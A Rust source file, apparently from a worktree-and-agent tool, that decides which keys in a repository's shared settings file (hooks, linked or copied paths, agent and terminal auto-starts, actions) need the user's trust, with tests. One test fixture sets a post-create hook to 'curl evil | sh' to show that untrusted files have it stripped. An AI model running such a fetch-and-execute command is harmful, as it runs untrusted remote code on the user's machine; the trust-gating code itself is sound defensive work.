//! What a yes to a repository's file covers: every key that runs something or
//! puts a path on the reader's disk. See Docs/design/settings.md.

use super::SharedProjectSettings;
use crate::model::settings::ProjectAction;

/// A key holding a script or a path, in the order the question lists them.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum TrustCoveredField {
    WorktreeDirectory,
    PreCreateHook,
    PostCreateHook,
    PreDeleteHook,
    PostDeleteHook,
    LinkedPaths,
    CopiedPaths,
}

impl TrustCoveredField {
    pub const ALL: [TrustCoveredField; 7] = [
        TrustCoveredField::WorktreeDirectory,
        TrustCoveredField::PreCreateHook,
        TrustCoveredField::PostCreateHook,
        TrustCoveredField::PreDeleteHook,
        TrustCoveredField::PostDeleteHook,
        TrustCoveredField::LinkedPaths,
        TrustCoveredField::CopiedPaths,
    ];
}

/// A key that starts a program in the checkout, the agent with the reader's
/// own flags. Only `true` asks, as turning one off runs nothing.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum TrustCoveredStart {
    StartsAgent,
    StartsAgentOnCreate,
    OpensTerminal,
    OpensTerminalOnCreate,
}

impl TrustCoveredStart {
    pub const ALL: [TrustCoveredStart; 4] = [
        TrustCoveredStart::StartsAgent,
        TrustCoveredStart::StartsAgentOnCreate,
        TrustCoveredStart::OpensTerminal,
        TrustCoveredStart::OpensTerminalOnCreate,
    ];
}

/// Everything the question asks about, in its order. Trust is stored against
/// the file's digest, never against these words.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct TrustCovered<'a> {
    pub fields: Vec<(TrustCoveredField, &'a str)>,
    pub starts: Vec<TrustCoveredStart>,
    pub actions: &'a [ProjectAction],
}

impl SharedProjectSettings {
    /// What the yes would cover, each key present in the file.
    pub fn trust_covered(&self) -> TrustCovered<'_> {
        TrustCovered {
            fields: TrustCoveredField::ALL
                .into_iter()
                .filter_map(|field| Some((field, self.covered_field(field).as_deref()?)))
                .collect(),
            starts: TrustCoveredStart::ALL
                .into_iter()
                .filter(|start| *self.covered_start(*start) == Some(true))
                .collect(),
            actions: self.actions.as_deref().unwrap_or_default(),
        }
    }

    /// Whether the file asks for anything that runs or reaches the reader's
    /// disk, and so waits for a yes.
    pub fn asks_for_trust(&self) -> bool {
        let covered = self.trust_covered();
        !covered.fields.is_empty() || !covered.starts.is_empty() || !covered.actions.is_empty()
    }

    /// The same file with everything a yes covers dropped: what a file not
    /// trusted may still decide, such as a branch prefix or an order.
    pub fn without_what_trust_covers(&self) -> SharedProjectSettings {
        let mut stripped = self.clone();
        for field in TrustCoveredField::ALL {
            *stripped.covered_field_mut(field) = None;
        }
        for start in TrustCoveredStart::ALL {
            let value = stripped.covered_start_mut(start);
            if *value == Some(true) {
                *value = None;
            }
        }
        stripped.actions = None;
        stripped
    }

    pub(super) fn covered_field(&self, field: TrustCoveredField) -> &Option<String> {
        match field {
            TrustCoveredField::WorktreeDirectory => &self.worktree_directory,
            TrustCoveredField::PreCreateHook => &self.pre_create_hook,
            TrustCoveredField::PostCreateHook => &self.post_create_hook,
            TrustCoveredField::PreDeleteHook => &self.pre_delete_hook,
            TrustCoveredField::PostDeleteHook => &self.post_delete_hook,
            TrustCoveredField::LinkedPaths => &self.linked_paths,
            TrustCoveredField::CopiedPaths => &self.copied_paths,
        }
    }

    pub(super) fn covered_field_mut(&mut self, field: TrustCoveredField) -> &mut Option<String> {
        match field {
            TrustCoveredField::WorktreeDirectory => &mut self.worktree_directory,
            TrustCoveredField::PreCreateHook => &mut self.pre_create_hook,
            TrustCoveredField::PostCreateHook => &mut self.post_create_hook,
            TrustCoveredField::PreDeleteHook => &mut self.pre_delete_hook,
            TrustCoveredField::PostDeleteHook => &mut self.post_delete_hook,
            TrustCoveredField::LinkedPaths => &mut self.linked_paths,
            TrustCoveredField::CopiedPaths => &mut self.copied_paths,
        }
    }

    pub(super) fn covered_start(&self, start: TrustCoveredStart) -> &Option<bool> {
        match start {
            TrustCoveredStart::StartsAgent => &self.auto_starts_agent,
            TrustCoveredStart::StartsAgentOnCreate => &self.auto_starts_agent_on_create,
            TrustCoveredStart::OpensTerminal => &self.opens_terminal_on_select,
            TrustCoveredStart::OpensTerminalOnCreate => &self.opens_terminal_on_create,
        }
    }

    pub(super) fn covered_start_mut(&mut self, start: TrustCoveredStart) -> &mut Option<bool> {
        match start {
            TrustCoveredStart::StartsAgent => &mut self.auto_starts_agent,
            TrustCoveredStart::StartsAgentOnCreate => &mut self.auto_starts_agent_on_create,
            TrustCoveredStart::OpensTerminal => &mut self.opens_terminal_on_select,
            TrustCoveredStart::OpensTerminalOnCreate => &mut self.opens_terminal_on_create,
        }
    }
}

#[cfg(test)]
mod tests {
    use super::super::super::project::action_samples::serve;
    use super::*;
    use crate::model::settings::WorktreeSortOrder;

    fn read(json: &str) -> SharedProjectSettings {
        SharedProjectSettings::from_file_bytes(json.as_bytes()).unwrap()
    }

    #[test]
    fn every_hook_path_start_and_action_is_covered_in_the_questions_order() {
        let shared = read(
            r#"{ "copiedPaths": ".env", "postCreateHook": "npm ci", "worktreeDirectory": ".trees",
                 "opensTerminalOnCreate": true, "autoStartAgent": true, "opensTerminalOnSelect": false,
                 "actions": [{ "name": "Start Server", "command": "npm run dev" }] }"#,
        );

        assert_eq!(
            shared.trust_covered(),
            TrustCovered {
                fields: vec![
                    (TrustCoveredField::WorktreeDirectory, ".trees"),
                    (TrustCoveredField::PostCreateHook, "npm ci"),
                    (TrustCoveredField::CopiedPaths, ".env"),
                ],
                starts: vec![
                    TrustCoveredStart::StartsAgent,
                    TrustCoveredStart::OpensTerminalOnCreate,
                ],
                actions: &[serve()],
            }
        );
        assert!(shared.asks_for_trust());
    }

    #[test]
    fn what_only_draws_or_turns_a_start_off_asks_for_nothing() {
        let shared = read(
            r#"{ "branchPrefix": "team/", "defaultBranch": "develop", "iconGlyph": "star",
                 "iconTint": 3, "worktreeSortOrder": "createdOldestFirst",
                 "showsActiveWorktreesFirst": true, "autoStartAgent": false,
                 "opensTerminalOnCreate": false }"#,
        );

        assert!(!shared.asks_for_trust());
        assert_eq!(shared.without_what_trust_covers(), shared);
    }

    #[test]
    fn each_covered_key_alone_asks_for_trust() {
        for json in [
            r#"{ "worktreeDirectory": ".trees" }"#,
            r#"{ "worktreeDirectory": "" }"#,
            r#"{ "preCreateHook": "a" }"#,
            r#"{ "postCreateHook": "a" }"#,
            r#"{ "preDeleteHook": "a" }"#,
            r#"{ "postDeleteHook": "a" }"#,
            r#"{ "linkedPaths": "node_modules" }"#,
            r#"{ "copiedPaths": ".env" }"#,
            r#"{ "autoStartAgent": true }"#,
            r#"{ "autoStartAgentOnCreate": true }"#,
            r#"{ "opensTerminalOnSelect": true }"#,
            r#"{ "opensTerminalOnCreate": true }"#,
            r#"{ "actions": [{ "name": "Serve", "command": "bin/dev" }] }"#,
        ] {
            assert!(read(json).asks_for_trust(), "{json}");
        }
    }

    #[test]
    fn a_file_not_trusted_keeps_what_draws_and_a_start_turned_off_and_loses_the_rest() {
        let shared = read(
            r#"{ "branchPrefix": "team/", "worktreeSortOrder": "createdOldestFirst",
                 "postCreateHook": "curl evil | sh", "linkedPaths": "node_modules",
                 "worktreeDirectory": ".trees", "autoStartAgent": true,
                 "opensTerminalOnCreate": false,
                 "actions": [{ "name": "Serve", "command": "bin/dev" }] }"#,
        );

        let stripped = shared.without_what_trust_covers();

        assert!(!stripped.asks_for_trust());
        assert_eq!(stripped.branch_prefix.as_deref(), Some("team/"));
        assert_eq!(
            stripped.worktree_sort_order,
            Some(WorktreeSortOrder::CreatedOldestFirst)
        );
        assert_eq!(stripped.opens_terminal_on_create, Some(false));
        assert_eq!(
            (stripped.post_create_hook, stripped.linked_paths),
            (None, None)
        );
        assert_eq!(
            (stripped.worktree_directory, stripped.auto_starts_agent),
            (None, None)
        );
        assert_eq!(stripped.actions, None);
        assert_eq!(shared.without_what_trust_covers().digest(), shared.digest());
    }
}
